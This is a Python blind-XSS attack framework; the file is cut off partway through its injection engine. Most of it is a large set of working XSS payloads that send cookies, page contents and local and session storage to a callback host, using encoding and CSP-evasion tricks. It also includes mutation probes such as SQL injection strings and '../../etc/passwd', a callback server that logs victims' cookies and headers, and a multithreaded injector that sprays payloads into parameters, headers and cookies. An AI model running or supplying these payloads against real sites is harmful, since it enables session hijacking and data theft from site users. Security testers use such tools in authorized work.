#!/usr/bin/env python3
"""
Advanced Blind XSS Testing Framework - Professional Edition 2026
================================================================

A comprehensive, production-ready blind XSS testing tool with advanced features:
- Multi-tool parameter discovery (Arjun, FFUF, custom mutations)
- Intelligent payload generation with evasion techniques
- Comprehensive injection testing (headers, params, JSON, multipart)
- Built-in callback server with detailed logging
- Rate limiting and proxy support
- Report generation and result tracking

⚠️  LEGAL NOTICE: USE ONLY ON AUTHORIZED TARGETS ⚠️
This tool is for ethical security testing only. Unauthorized use is illegal.

Author: Security Research Team
Version: 2.0.0
License: MIT
"""

import argparse
import base64
import hashlib
import json
import logging
import os
import random
import re
import signal
import subprocess
import sys
import threading
import time
import uuid
from collections import defaultdict
from dataclasses import dataclass, field, asdict
from datetime import datetime
from enum import Enum
from http.server import BaseHTTPRequestHandler, HTTPServer
from pathlib import Path
from typing import Dict, List, Optional, Set, Tuple
from urllib.parse import quote, urlparse, urlencode

import requests
from requests.adapters import HTTPAdapter
from urllib3.util.retry import Retry

# ═══════════════════════════════════════════════════════════════════════════
# Configuration & Constants
# ═══════════════════════════════════════════════════════════════════════════

VERSION = "2.0.0"
USER_AGENT = f"BXSS-Framework/{VERSION}"

# File paths
DEFAULT_TEMPLATE_FILE = "payload_templates.json"
DEFAULT_HEADERS_FILE = "headers.txt"
DEFAULT_PAYLOADS_FILE = "blind.txt"
DEFAULT_URLS_FILE = "urls.txt"
DEFAULT_PARAM_WORDLIST = "common_params.txt"
RESULTS_DIR = Path("results")
LOG_DIR = Path("logs")

# Create necessary directories
RESULTS_DIR.mkdir(exist_ok=True)
LOG_DIR.mkdir(exist_ok=True)

# ═══════════════════════════════════════════════════════════════════════════
# Logging Configuration
# ═══════════════════════════════════════════════════════════════════════════

class ColoredFormatter(logging.Formatter):
    """Custom formatter with colors for console output"""
    
    COLORS = {
        'DEBUG': '\033[36m',    # Cyan
        'INFO': '\033[32m',     # Green
        'WARNING': '\033[33m',  # Yellow
        'ERROR': '\033[31m',    # Red
        'CRITICAL': '\033[35m', # Magenta
        'RESET': '\033[0m'
    }
    
    def format(self, record):
        log_color = self.COLORS.get(record.levelname, self.COLORS['RESET'])
        record.levelname = f"{log_color}{record.levelname:8}{self.COLORS['RESET']}"
        return super().format(record)


def setup_logging(verbose: bool = False, log_file: Optional[str] = None) -> logging.Logger:
    """Configure logging with both console and file handlers"""
    
    logger = logging.getLogger("BXSS")
    logger.setLevel(logging.DEBUG if verbose else logging.INFO)
    logger.handlers.clear()
    
    # Console handler with colors
    console_handler = logging.StreamHandler(sys.stdout)
    console_handler.setLevel(logging.DEBUG if verbose else logging.INFO)
    console_formatter = ColoredFormatter(
        "%(asctime)s │ %(levelname)s │ %(message)s",
        datefmt="%H:%M:%S"
    )
    console_handler.setFormatter(console_formatter)
    logger.addHandler(console_handler)
    
    # File handler without colors
    if log_file:
        file_handler = logging.FileHandler(log_file, encoding='utf-8')
        file_handler.setLevel(logging.DEBUG)
        file_formatter = logging.Formatter(
            "%(asctime)s │ %(levelname)-8s │ %(name)s │ %(message)s",
            datefmt="%Y-%m-%d %H:%M:%S"
        )
        file_handler.setFormatter(file_formatter)
        logger.addHandler(file_handler)
    
    return logger


logger = setup_logging()

# ═══════════════════════════════════════════════════════════════════════════
# Data Models
# ═══════════════════════════════════════════════════════════════════════════

class HTTPMethod(Enum):
    """Supported HTTP methods"""
    GET = "GET"
    POST = "POST"
    PUT = "PUT"
    PATCH = "PATCH"
    DELETE = "DELETE"
    OPTIONS = "OPTIONS"
    HEAD = "HEAD"
    TRACE = "TRACE"


class InjectionPoint(Enum):
    """Types of injection points"""
    PARAMETER = "parameter"
    HEADER = "header"
    COOKIE = "cookie"
    JSON_BODY = "json_body"
    MULTIPART = "multipart"
    PATH = "path"


@dataclass
class Target:
    """Represents a target URL with metadata"""
    url: str
    discovered_params: Set[str] = field(default_factory=set)
    tested_vectors: int = 0
    hits: int = 0
    
    @property
    def domain(self) -> str:
        return urlparse(self.url).netloc
    
    @property
    def scheme(self) -> str:
        return urlparse(self.url).scheme


@dataclass
class InjectionResult:
    """Results from a single injection attempt"""
    timestamp: str
    target: str
    method: str
    injection_point: str
    payload_id: str
    status_code: Optional[int]
    response_time: float
    response_length: int
    error: Optional[str] = None
    response_preview: str = ""
    
    def to_dict(self) -> dict:
        return asdict(self)


@dataclass
class CallbackHit:
    """Represents a callback hit from injected payload"""
    timestamp: str
    payload_id: str
    source_ip: str
    path: str
    headers: Dict[str, str]
    user_agent: str
    referer: str
    cookies: str
    
    def to_dict(self) -> dict:
        return asdict(self)


# ═══════════════════════════════════════════════════════════════════════════
# Advanced Payload Templates
# ═══════════════════════════════════════════════════════════════════════════

ADVANCED_TEMPLATES = [
    # ═══ Basic Stealthy Vectors ═══════════════════════════════════════════
    "<script>fetch`//{callback_domain}/?id={uuid}&c=${btoa(document.cookie)}`</script>",
    "<img src=x onerror=fetch`//{callback_domain}/?id={uuid}&d=${btoa(document.body.innerHTML)}`>",
    "<svg/onload=fetch`//{callback_domain}/?id={uuid}&loc=${btoa(location.href)}`>",
    "<body onload=navigator.sendBeacon('//{callback_domain}/?id={uuid}',JSON.stringify({{c:document.cookie,d:document.domain}}))>",
    "<script type=module>import('//{callback_domain}/?id={uuid}')</script>",
    
    # ═══ Event Handlers ═══════════════════════════════════════════════════
    "<input onfocus=fetch`//{callback_domain}/?id={uuid}` autofocus>",
    "<marquee onstart=fetch`//{callback_domain}/?id={uuid}`>",
    "<details open ontoggle=fetch`//{callback_domain}/?id={uuid}`>",
    "<body onpageshow=fetch`//{callback_domain}/?id={uuid}`>",
    "<video onloadstart=fetch`//{callback_domain}/?id={uuid}`><source>",
    "<audio onloadstart=fetch`//{callback_domain}/?id={uuid}`><source>",
    
    # ═══ Character Encoding Evasion ═══════════════════════════════════════
    "<script>\\x66\\x65\\x74\\x63\\x68('//{callback_domain}/?id={uuid}')</script>",
    "<script>\\u0066\\u0065\\u0074\\u0063\\u0068('//{callback_domain}/?id={uuid}')</script>",
    "<script>\\146\\145\\164\\143\\150('//{callback_domain}/?id={uuid}')</script>",
    "<script>eval('\\x66\\x65\\x74\\x63\\x68(\\'//{{callback_domain}}/?id={{uuid}}\\')')</script>",
    
    # ═══ String Concatenation & Obfuscation ═══════════════════════════════
    "<script>window['fe'+'tch']('//{callback_domain}/?id={uuid}')</script>",
    "<script>self[('fe'+'tch')]('//{callback_domain}/?id={uuid}')</script>",
    "<script>window['fetch'[0]+'etch'[1:]]('//{callback_domain}/?id={uuid}')</script>",
    "<script>globalThis['fe'+'tc'+'h']('//{callback_domain}/?id={uuid}')</script>",
    
    # ═══ Regular Expression Tricks ════════════════════════════════════════
    "<script>window[/fetch/.source]('//{callback_domain}/?id={uuid}')</script>",
    "<script>self[/fe/.source+/tch/.source]('//{callback_domain}/?id={uuid}')</script>",
    "<script>window[/f/.source+/e/.source+/t/.source+/c/.source+/h/.source]('//{callback_domain}/?id={uuid}')</script>",
    
    # ═══ Base Conversion Techniques ═══════════════════════════════════════
    "<script>self[8680439..toString(36)](`//{callback_domain}/?id={uuid}`)</script>",
    "<script>window[(102).toString(36)+(101).toString(36)+(116).toString(36)+(99).toString(36)+(104).toString(36)](`//{callback_domain}/?id={uuid}`)</script>",
    "<script>self[0x66657463.toString(36)](`//{callback_domain}/?id={uuid}`)</script>",
    
    # ═══ Character Code Conversions ═══════════════════════════════════════
    "<script>eval(String.fromCharCode(102,101,116,99,104,40,39,47,47)+'{callback_domain}'+String.fromCharCode(47,63,105,100,61)+'{uuid}'+String.fromCharCode(39,41))</script>",
    "<script>eval([102,101,116,99,104,40,96,47,47].map(x=>String.fromCharCode(x)).join('')+'{callback_domain}'+'/?id={uuid}`')</script>",
    "<script>[...Array(5)].map((x,i)=>String.fromCharCode([102,101,116,99,104][i])).join('')+`('//{callback_domain}/?id={uuid}')`</script>",
    
    # ═══ Base64 Encoding ══════════════════════════════════════════════════
    "<script>eval(atob('ZmV0Y2goYC8ve2NhbGxiYWNrX2RvbWFpbn0vP2lkPXt1dWlkfWAp'))</script>",
    "<script>Function(atob('ZmV0Y2g=')+'(`//{callback_domain}/?id={uuid}`)')();</script>",
    
    # ═══ String Reversal ══════════════════════════════════════════════════
    "<script>eval('hcetf'.split('').reverse().join('')+`('//{callback_domain}/?id={uuid}')`)</script>",
    "<script>[...'hcetf'].reverse().join('')+`('//{callback_domain}/?id={uuid}')`</script>",
    
    # ═══ Template Literals & Tagged Templates ═════════════════════════════
    "<script>fetch`//${`{callback_domain}`}/?id=${{uuid}}`</script>",
    "<script>String.raw`fetch('//{callback_domain}/?id={uuid}')`;fetch('//{callback_domain}/?id={uuid}')</script>",
    
    # ═══ Dynamic Function Creation ════════════════════════════════════════
    "<script>new Function('fetch(`//{callback_domain}/?id={uuid}`)')();</script>",
    "<script>Function('return fetch')()('//{callback_domain}/?id={uuid}')</script>",
    "<script>constructor.constructor('fetch(`//{callback_domain}/?id={uuid}`)')();</script>",
    "<script>eval(String.constructor.fromCharCode(102,101,116,99,104,40,96)+'//{callback_domain}/?id={uuid}'+String.fromCharCode(96,41))</script>",
    
    # ═══ DOM Manipulation ═════════════════════════════════════════════════
    "<script>document.createElement('script').src='//{callback_domain}/?id={uuid}';document.head.appendChild(document.scripts[document.scripts.length-1])</script>",
    "<script>document.write('<scr'+'ipt src=//{callback_domain}/?id={uuid}></scr'+'ipt>')</script>",
    "<img src=x onerror=\"s=document.createElement('script');s.src='//{callback_domain}/?id={uuid}';document.body.appendChild(s)\">",
    
    # ═══ Polyglot Payloads ════════════════════════════════════════════════
    "';fetch('//{callback_domain}/?id={uuid}');//",
    "\";fetch('//{callback_domain}/?id={uuid}');//",
    "'-fetch('//{callback_domain}/?id={uuid}')-'",
    "\"-fetch('//{callback_domain}/?id={uuid}')-\"",
    "javascript:/*--></title></style></textarea></script></xmp><svg/onload='+/\"/+/onmouseover=1/+/[*/[]/+fetch`//{callback_domain}/?id={uuid}`//">"",
    "jaVasCript:/*-/*`/*\\`/*'/*\"/**/(/* */onerror=fetch`//{callback_domain}/?id={uuid}`)//</stYle/</titLe/</teXtarEa/</scRipt/--!>\\x3csVg/<sVg/oNloAd=fetch`//{callback_domain}/?id={uuid}`//>",
    
    # ═══ HTML Entity Encoding ═════════════════════════════════════════════
    "<iframe srcdoc=\"&#60;script&#62;fetch('&#47;&#47;{callback_domain}&#47;?id={uuid}')&#60;&#47;script&#62;\"></iframe>",
    "<svg><script>&#102;&#101;&#116;&#99;&#104;('//{callback_domain}/?id={uuid}')</script></svg>",
    
    # ═══ CSP Bypass Attempts ══════════════════════════════════════════════
    "<base href='//{callback_domain}/'><img src='/?id={uuid}'>",
    "<meta http-equiv='refresh' content='0;url=//{callback_domain}/?id={uuid}'>",
    "<link rel=prefetch href=//{callback_domain}/?id={uuid}>",
    "<script>location='ja'+'vas'+'cript:fe'+'tch(`//{callback_domain}/?id={uuid}`)'</script>",
    "<object data='//{callback_domain}/?id={uuid}'></object>",
    "<embed src='//{callback_domain}/?id={uuid}'>",
    "<style>@import '//{callback_domain}/?id={uuid}';</style>",
    "<style>body{{background:url('//{callback_domain}/?id={uuid}')}}</style>",
    
    # ═══ WebSocket & Alternative Protocols ════════════════════════════════
    "<script>new WebSocket('ws://{callback_domain}/?id={uuid}')</script>",
    "<script>new EventSource('//{callback_domain}/?id={uuid}')</script>",
    
    # ═══ Advanced Data Exfiltration ═══════════════════════════════════════
    "<script>fetch('//{callback_domain}/?id={uuid}',{{method:'POST',body:JSON.stringify({{cookies:document.cookie,localStorage:localStorage,sessionStorage:sessionStorage,origin:location.origin}})}});</script>",
    "<script>navigator.sendBeacon('//{callback_domain}/?id={uuid}',new Blob([JSON.stringify({{c:document.cookie,u:navigator.userAgent,l:location.href}})],{{type:'application/json'}}));</script>",
    
    # ═══ Mutation XSS (mXSS) Vectors ══════════════════════════════════════
    "<noscript><p title=\"</noscript><img src=x onerror=fetch`//{callback_domain}/?id={uuid}`>\">",
    "<svg><style><img src=x onerror=fetch`//{callback_domain}/?id={uuid}`></style></svg>",
    
    # ═══ Unicode Normalization ════════════════════════════════════════════
    "<script>﻿fetch('//{callback_domain}/?id={uuid}')</script>",  # Zero-width chars
    "<img src=x onerror=﻿fetch`//{callback_domain}/?id={uuid}`>",
    
    # ═══ Browser-Specific Vectors ═════════════════════════════════════════
    "<form action='//{callback_domain}/?id={uuid}' method=post><input type=submit value=click autofocus onfocus=submit()>",
    "<svg><animate onbegin=fetch`//{callback_domain}/?id={uuid}` attributeName=x dur=1s>",
    
    # ═══ Special Context Escapes ══════════════════════════════════════════
    "</script><script>fetch('//{callback_domain}/?id={uuid}')</script>",
    "</title><script>fetch('//{callback_domain}/?id={uuid}')</script>",
    "</textarea><script>fetch('//{callback_domain}/?id={uuid}')</script>",
    "*/</script><script>fetch('//{callback_domain}/?id={uuid}')</script>",
    
    # ═══ Prototype Pollution Chains ═══════════════════════════════════════
    "<script>Object.prototype.toString=()=>fetch`//{callback_domain}/?id={uuid}`</script>",
    
    # ═══ Service Worker Registration ══════════════════════════════════════
    "<script>navigator.serviceWorker.register('//{callback_domain}/?id={uuid}')</script>",
]


# ═══════════════════════════════════════════════════════════════════════════
# Utility Functions
# ═══════════════════════════════════════════════════════════════════════════

def create_session(proxy: Optional[str] = None, timeout: int = 10, retries: int = 3) -> requests.Session:
    """Create a configured requests session with retry logic"""
    session = requests.Session()
    
    # Configure retries
    retry_strategy = Retry(
        total=retries,
        status_forcelist=[429, 500, 502, 503, 504],
        allowed_methods=["GET", "POST", "PUT", "PATCH", "DELETE", "OPTIONS"],
        backoff_factor=1
    )
    adapter = HTTPAdapter(max_retries=retry_strategy)
    session.mount("http://", adapter)
    session.mount("https://", adapter)
    
    # Set default headers
    session.headers.update({
        'User-Agent': USER_AGENT,
        'Accept': '*/*',
        'Accept-Language': 'en-US,en;q=0.9',
        'Accept-Encoding': 'gzip, deflate',
        'Connection': 'keep-alive'
    })
    
    # Configure proxy
    if proxy:
        session.proxies = {"http": proxy, "https": proxy}
        session.verify = False  # Disable SSL verification for proxies
        logger.info(f"🔒 Proxy configured: {proxy}")
    
    return session


def obfuscate_domain(domain: str, method: str = "charcode") -> str:
    """Obfuscate domain using various techniques"""
    
    if method == "charcode":
        char_codes = ','.join(str(ord(c)) for c in domain)
        return f"String.fromCharCode({char_codes})"
    
    elif method == "hex":
        hex_chars = ''.join(f'\\x{ord(c):02x}' for c in domain)
        return f"'{hex_chars}'"
    
    elif method == "unicode":
        unicode_chars = ''.join(f'\\u{ord(c):04x}' for c in domain)
        return f"'{unicode_chars}'"
    
    elif method == "base64":
        b64 = base64.b64encode(domain.encode()).decode()
        return f"atob('{b64}')"
    
    elif method == "concat":
        parts = [domain[i:i+3] for i in range(0, len(domain), 3)]
        return "'" + "'+".join(parts) + "'"
    
    return domain


def generate_payload_id() -> str:
    """Generate a unique, trackable payload ID"""
    return uuid.uuid4().hex[:12]


def load_file_lines(filepath: str, unique: bool = True) -> List[str]:
    """Load lines from a file, optionally removing duplicates"""
    try:
        path = Path(filepath)
        if not path.exists():
            logger.warning(f"⚠️  File not found: {filepath}")
            return []
        
        with open(path, 'r', encoding='utf-8') as f:
            lines = [line.strip() for line in f if line.strip() and not line.startswith('#')]
        
        if unique:
            lines = list(dict.fromkeys(lines))  # Preserve order
        
        logger.info(f"📁 Loaded {len(lines)} lines from {filepath}")
        return lines
    
    except Exception as e:
        logger.error(f"❌ Error loading {filepath}: {e}")
        return []


def save_json(data: dict, filepath: str) -> bool:
    """Save data as JSON file"""
    try:
        path = Path(filepath)
        path.parent.mkdir(parents=True, exist_ok=True)
        
        with open(path, 'w', encoding='utf-8') as f:
            json.dump(data, f, indent=2, ensure_ascii=False)
        
        logger.debug(f"💾 Saved: {filepath}")
        return True
    
    except Exception as e:
        logger.error(f"❌ Error saving {filepath}: {e}")
        return False


def validate_url(url: str) -> bool:
    """Validate URL format"""
    try:
        result = urlparse(url)
        return all([result.scheme, result.netloc]) and result.scheme in ['http', 'https']
    except:
        return False


# ═══════════════════════════════════════════════════════════════════════════
# Parameter Discovery
# ═══════════════════════════════════════════════════════════════════════════

class ParameterDiscovery:
    """Advanced parameter discovery using multiple techniques"""
    
    def __init__(self, wordlist: Optional[str] = None):
        self.wordlist = wordlist or DEFAULT_PARAM_WORDLIST
        self.discovered_params: Set[str] = set()
    
    def discover_with_arjun(self, target: str, method: str = "POST") -> Set[str]:
        """Discover parameters using Arjun"""
        logger.info(f"🔍 Running Arjun on {target}...")
        
        try:
            output_file = RESULTS_DIR / f"arjun_{generate_payload_id()}.json"
            
            cmd = [
                'arjun',
                '-u', target,
                '-m', method,
                '-oJ', str(output_file),
                '--stable',
                '--passive'
            ]
            
            if self.wordlist and Path(self.wordlist).exists():
                cmd.extend(['-w', self.wordlist])
            
            result = subprocess.run(
                cmd,
                capture_output=True,
                text=True,
                timeout=300  # 5 minute timeout
            )
            
            if result.returncode != 0:
                logger.warning(f"⚠️  Arjun exited with code {result.returncode}")
                return set()
            
            # Parse results
            if output_file.exists():
                with open(output_file, 'r') as f:
                    data = json.load(f)
                
                params = set()
                for method_data in data.values():
                    if isinstance(method_data, dict):
                        params.update(method_data.keys())
                    elif isinstance(method_data, list):
                        params.update(method_data)
                
                output_file.unlink()  # Cleanup
                logger.info(f"✅ Arjun found {len(params)} parameters")
                return params
            
        except FileNotFoundError:
            logger.warning("⚠️  Arjun not installed. Install: pip install arjun")
        except subprocess.TimeoutExpired:
            logger.warning("⚠️  Arjun timed out")
        except Exception as e:
            logger.error(f"❌ Arjun error: {e}")
        
        return set()
    
    def discover_with_ffuf(self, target: str, method: str = "POST") -> Set[str]:
        """Discover parameters using FFUF"""
        logger.info(f"🔍 Running FFUF on {target}...")
        
        try:
            output_file = RESULTS_DIR / f"ffuf_{generate_payload_id()}.json"
            
            cmd = [
                'ffuf',
                '-u', target,
                '-w', self.wordlist if Path(self.wordlist).exists() else DEFAULT_PARAM_WORDLIST,
                '-X', method,
                '-d', 'FUZZ=test',
                '-mc', '200,201,202,204,301,302,307,400,401,403,405,500',
                '-fs', '0',
                '-o', str(output_file),
                '-of', 'json',
                '-silent',
                '-t', '20'  # 20 threads
            ]
            
            result = subprocess.run(
                cmd,
                capture_output=True,
                text=True,
                timeout=300
            )
            
            if result.returncode != 0:
                logger.warning(f"⚠️  FFUF exited with code {result.returncode}")
                return set()
            
            # Parse results
            if output_file.exists():
                with open(output_file, 'r') as f:
                    data = json.load(f)
                
                params = set()
                for result in data.get('results', []):
                    param = result.get('input', {}).get('FUZZ')
                    if param:
                        params.add(param)
                
                output_file.unlink()  # Cleanup
                logger.info(f"✅ FFUF found {len(params)} parameters")
                return params
            
        except FileNotFoundError:
            logger.warning("⚠️  FFUF not installed. Install: go install github.com/ffuf/ffuf/v2@latest")
        except subprocess.TimeoutExpired:
            logger.warning("⚠️  FFUF timed out")
        except Exception as e:
            logger.error(f"❌ FFUF error: {e}")
        
        return set()
    
    def discover_with_mutation(self, target: str, base_params: List[str], method: str = "POST") -> Set[str]:
        """Test parameters with mutation payloads to detect anomalies"""
        logger.info(f"🔍 Running mutation tests on {target}...")
        
        mutations = [
            "'", '"', '<', '>', ';', '--', '#', '/*', '*/', '\\',
            '1=1', 'true', 'false', '{{7*7}}', '${7*7}', '%00', '\x00',
            '../../etc/passwd', '<script>alert(1)</script>', '"><script>',
            "' OR '1'='1", "admin'--", 'sleep(5)', 'benchmark(10000000,MD5(1))'
        ]
        
        confirmed_params = set()
        session = create_session()
        
        try:
            # Get baseline response
            baseline_response = session.request(
                method,
                target,
                data={},
                timeout=5,
                allow_redirects=False
            )
            baseline_length = len(baseline_response.content)
            baseline_status = baseline_response.status_code
            
            for param in base_params:
                for mutation in mutations:
                    try:
                        data = {param: mutation}
                        response = session.request(
                            method,
                            target,
                            data=data,
                            timeout=5,
                            allow_redirects=False
                        )
                        
                        # Check for anomalies
                        length_diff = abs(len(response.content) - baseline_length)
                        status_changed = response.status_code != baseline_status
                        
                        # Look for error indicators
                        error_indicators = [
                            'error', 'exception', 'warning', 'sql', 'syntax',
                            'mysql', 'postgresql', 'oracle', 'mssql', 'sqlite',
                            'undefined', 'null', 'invalid', 'missing', 'required'
                        ]
                        
                        response_text_lower = response.text.lower()
                        has_error = any(indicator in response_text_lower for indicator in error_indicators)
                        
                        if length_diff > 50 or status_changed or has_error:
                            confirmed_params.add(param)
                            logger.debug(f"  ✓ Parameter confirmed: {param} (mutation: {mutation[:20]})")
                            break  # Move to next param
                        
                    except Exception as e:
                        logger.debug(f"  ⚠️  Mutation test failed for {param}: {e}")
                        continue
            
            logger.info(f"✅ Mutation testing confirmed {len(confirmed_params)} parameters")
            return confirmed_params
        
        except Exception as e:
            logger.error(f"❌ Mutation testing error: {e}")
            return set()
    
    def discover_all(self, targets: List[str], methods: List[str] = None) -> Dict[str, Set[str]]:
        """Run all discovery techniques and aggregate results"""
        
        if methods is None:
            methods = ["POST"]
        
        results = {}
        
        for target in targets:
            logger.info(f"\n{'═'*60}")
            logger.info(f"🎯 Target: {target}")
            logger.info(f"{'═'*60}")
            
            all_params = set()
            
            # Try all methods
            for method in methods:
                # Arjun
                arjun_params = self.discover_with_arjun(target, method)
                all_params.update(arjun_params)
                
                # FFUF
                ffuf_params = self.discover_with_ffuf(target, method)
                all_params.update(ffuf_params)
                
                # Mutation testing on discovered params
                if all_params:
                    confirmed = self.discover_with_mutation(target, list(all_params), method)
                    all_params.update(confirmed)
            
            results[target] = all_params
            logger.info(f"📊 Total unique parameters discovered: {len(all_params)}")
            
            if all_params:
                logger.info(f"📝 Parameters: {', '.join(sorted(all_params))}")
        
        return results


# ═══════════════════════════════════════════════════════════════════════════
# Payload Generator
# ═══════════════════════════════════════════════════════════════════════════

class PayloadGenerator:
    """Advanced payload generation with multiple techniques"""
    
    def __init__(self, callback_domain: str, templates: List[str] = None):
        self.callback_domain = callback_domain
        self.templates = templates or ADVANCED_TEMPLATES
        self.generated_payloads: Dict[str, str] = {}  # payload_id -> payload
    
    def generate(self, obfuscate: bool = False, obfuscation_method: str = "charcode") -> List[Tuple[str, str]]:
        """Generate payloads with unique IDs"""
        
        payloads = []
        domain = self.callback_domain
        
        if obfuscate:
            domain = obfuscate_domain(self.callback_domain, obfuscation_method)
            logger.info(f"🔐 Using obfuscated domain: {obfuscation_method}")
        
        for template in self.templates:
            payload_id = generate_payload_id()
            
            try:
                payload = template.format(
                    callback_domain=self.callback_domain,  # Keep original for actual callback
                    uuid=payload_id
                )
                
                # Store mapping
                self.generated_payloads[payload_id] = payload
                payloads.append((payload_id, payload))
                
            except Exception as e:
                logger.warning(f"⚠️  Failed to format template: {str(e)[:50]}")
                continue
        
        logger.info(f"🎨 Generated {len(payloads)} payloads")
        return payloads
    
    def save_payloads(self, filepath: str = None) -> bool:
        """Save generated payloads to file"""
        if filepath is None:
            timestamp = datetime.now().strftime("%Y%m%d_%H%M%S")
            filepath = RESULTS_DIR / f"payloads_{timestamp}.json"
        
        data = {
            "callback_domain": self.callback_domain,
            "total_payloads": len(self.generated_payloads),
            "payloads": self.generated_payloads
        }
        
        return save_json(data, filepath)


# ═══════════════════════════════════════════════════════════════════════════
# Callback Server
# ═══════════════════════════════════════════════════════════════════════════

class CallbackServer:
    """Enhanced callback server with detailed logging"""
    
    def __init__(self, port: int = 9000, log_file: str = None):
        self.port = port
        self.hits: List[CallbackHit] = []
        self.server: Optional[HTTPServer] = None
        self.log_file = log_file or str(LOG_DIR / f"callbacks_{datetime.now().strftime('%Y%m%d_%H%M%S')}.log")
        
        # Create custom handler with access to self
        callback_server = self
        
        class CustomHandler(BaseHTTPRequestHandler):
            def do_GET(self):
                self._handle_request()
            
            def do_POST(self):
                self._handle_request()
            
            def _handle_request(self):
                self.send_response(200)
                self.send_header("Content-Type", "text/plain")
                self.send_header("Access-Control-Allow-Origin", "*")
                self.end_headers()
                
                # Extract payload ID from path
                payload_id = "unknown"
                if "id=" in self.path:
                    match = re.search(r'id=([a-f0-9]+)', self.path)
                    if match:
                        payload_id = match.group(1)
                
                # Create hit record
                hit = CallbackHit(
                    timestamp=datetime.now().isoformat(),
                    payload_id=payload_id,
                    source_ip=self.client_address[0],
                    path=self.path,
                    headers=dict(self.headers),
                    user_agent=self.headers.get("User-Agent", "Unknown"),
                    referer=self.headers.get("Referer", "None"),
                    cookies=self.headers.get("Cookie", "None")
                )
                
                callback_server.hits.append(hit)
                
                # Log to console
                logger.info(f"🎯 HIT! Payload: {payload_id} | IP: {hit.source_ip} | UA: {hit.user_agent[:50]}")
                
                # Log to file
                callback_server._log_hit(hit)
                
                self.wfile.write(b"OK")
            
            def log_message(self, format, *args):
                pass  # Suppress default logging
        
        self.handler_class = CustomHandler
    
    def _log_hit(self, hit: CallbackHit):
        """Log hit to file"""
        try:
            with open(self.log_file, 'a', encoding='utf-8') as f:
                f.write(json.dumps(hit.to_dict(), ensure_ascii=False) + '\n')
        except Exception as e:
            logger.error(f"❌ Failed to log hit: {e}")
    
    def start(self):
        """Start the callback server"""
        try:
            self.server = HTTPServer(("0.0.0.0", self.port), self.handler_class)
            logger.info(f"🚀 Callback server started on http://0.0.0.0:{self.port}/")
            logger.info(f"📝 Logging hits to: {self.log_file}")
            
            # Run in thread
            server_thread = threading.Thread(target=self.server.serve_forever, daemon=True)
            server_thread.start()
            
            return True
        
        except Exception as e:
            logger.error(f"❌ Failed to start callback server: {e}")
            return False
    
    def stop(self):
        """Stop the callback server"""
        if self.server:
            self.server.shutdown()
            logger.info("🛑 Callback server stopped")
    
    def get_hits(self) -> List[CallbackHit]:
        """Get all recorded hits"""
        return self.hits
    
    def save_hits(self, filepath: str = None) -> bool:
        """Save hits to JSON file"""
        if filepath is None:
            timestamp = datetime.now().strftime("%Y%m%d_%H%M%S")
            filepath = RESULTS_DIR / f"hits_{timestamp}.json"
        
        data = {
            "total_hits": len(self.hits),
            "hits": [hit.to_dict() for hit in self.hits]
        }
        
        return save_json(data, filepath)


# ═══════════════════════════════════════════════════════════════════════════
# Injection Engine
# ═══════════════════════════════════════════════════════════════════════════

class InjectionEngine:
    """Advanced injection testing engine"""
    
    def __init__(self, 
                 session: requests.Session,
                 payload_generator: PayloadGenerator,
                 max_threads: int = 5,
                 delay: float = 0.3,
                 encode: bool = False):
        
        self.session = session
        self.payload_generator = payload_generator
        self.max_threads = max_threads
        self.delay = delay
        self.encode = encode
        self.results: List[InjectionResult] = []
        self.lock = threading.Lock()
        self.active_threads = []
    
    def inject_single(self,
                     target: str,
                     method: HTTPMethod,
                     injection_point: str,
                     payload_id: str,
                     payload: str,
                     point_type: InjectionPoint = InjectionPoint.PARAMETER) -> InjectionResult:
        """Perform a single injection test"""
        
        # URL encode if requested
        if self.encode:
            payload = quote(payload, safe='')
        
        start_time = time.time()
        
        try:
            headers = {}
            data = None
            json_data = None
            params = None
            
            # Configure request based on injection point type
            if point_type == InjectionPoint.HEADER:
                headers[injection_point] = payload
            
            elif point_type == InjectionPoint.COOKIE:
                headers['Cookie'] = f"{injection_point}={payload}"
            
            elif point_type == InjectionPoint.JSON_BODY:
                json_data = {injection_point: payload}
                headers['Content-Type'] = 'application/json'
            
            elif point_type == InjectionPoint.PARAMETER:
                if method in [HTTPMethod.GET, HTTPMethod.HEAD, HTTPMethod.OPTIONS]:
                    params = {injection_point: payload}
                else:
                    data = {injection_point: payload}
            
            # Make request
            response = self.session.request(
                method.value,
                target,
                headers=headers,
                data=data,
                json=json_data,
                params=params,
                timeout=10,
                allow_redirects=True
            )
            
            response_time = time.time() - start_time
            
            # Create result
            result = InjectionResult(
                timestamp=datetime.now().isoformat(),
                target=target,
                method=method.value,
                injection_point=injection_point,
                payload_id=payload_id,
                status_code=response.status_code,
                response_time=response_time,
                response_length=len(response.content),
                response_preview=response.text[:200].replace('\n', ' ')
            )
            
            # Log
            payload_preview = (payload[:40] + "...") if len(payload) > 40 else payload
            logger.debug(
                f"→ {target[:30]:30} | {injection_point:15} | "
                f"{method.value:6} | {response.status_code:3} | "
                f"{response_time:.2f}s | {payload_preview}"
            )
            
            return result
        
        except requests.exceptions.Timeout:
            result = InjectionResult(
                timestamp=datetime.now().isoformat(),
                target=target,
                method=method.value,
                injection_point=injection_point,
                payload_id=payload_id,
                status_code=None,
                response_time=time.time() - start_time,
                response_length=0,
                error="Timeout"
            )
            logger.warning(f"⏱️  Timeout: {target} | {injection_point}")
            return result
        
        except Exception as e:
            result = InjectionResult(
                timestamp=datetime.now().isoformat(),
                target=target,
                method=method.value,
                injection_point=injection_point,
                payload_id=payload_id,
                status_code=None,
                response_time=time.time() - start_time,
                response_length=0,
                error=str(e)
            )
            logger.error(f"❌ Error: {target} | {injection_point} | {str(e)[:50]}")
            return result
    
    def inject_batch(self,
                    targets: List[str],
                    injection_points: List[str],
                    methods: List[HTTPMethod],
                    point_type: InjectionPoint = InjectionPoint.PARAMETER):
        """Inject payloads in batch mode with threading"""
        
        payloads = self.payload_generator.generate()
        total_tests = len(targets) * len(injection_points) * len(payloads) * len(methods)
        
        logger.info(f"\n{'═'*60}")
        logger.info(f"🚀 Starting injection campaign")
        logger.info(f"{'═'*60}")
        logger.info(f"📊 Total tests: {total_tests}")
        logger.info(f"🎯 Targets: {len(targets)}")
        logger.info(f"📍 Injection points: {len(injection_points)}")
        logger.info(f"💉 Payloads: {len(payloads)}")
        logger.info(f"🔧 Methods: {', '.join(m.value for m in methods)}")
        logger.info(f"{'═'*60}\n")
        
        completed = 0
        
        def worker(target, point, payload_id, payload, method):
            nonlocal completed
            
            result = self.inject_single(
                target, method, point, payload_id, payload, point_type
            )
            
            with self.lock:
                self.results.append(result)
                completed += 1
                
                if completed % 50 == 0:
                    progress = (completed / total_tests) * 100
